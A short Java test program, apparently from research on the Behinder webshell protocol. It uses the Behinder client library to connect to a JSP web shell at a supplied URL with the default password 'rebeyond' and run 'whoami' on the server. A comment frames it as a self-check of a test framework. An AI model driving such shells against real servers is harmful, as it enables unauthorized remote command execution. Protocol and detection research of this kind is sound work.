import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** 官方 JSP 协议（LegacyCryptor + jsp_aes）：验证测试框架本身是否正常 */
public class WireJsp3 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "jsp");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", -1);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        try {
            System.out.println("[1] doConnect = " + svc.doConnect());
        } catch (Throwable t) {
            System.out.println("[1] doConnect ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
        try {
            JSONObject r = svc.runCmd("whoami", "C:/");
            System.out.println("[2] runCmd: status=" + r.optString("status")
                    + " msg=[" + r.optString("msg").trim().replace("\r", "") + "]");
        } catch (Throwable t) {
            System.out.println("[2] runCmd ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
    }
}
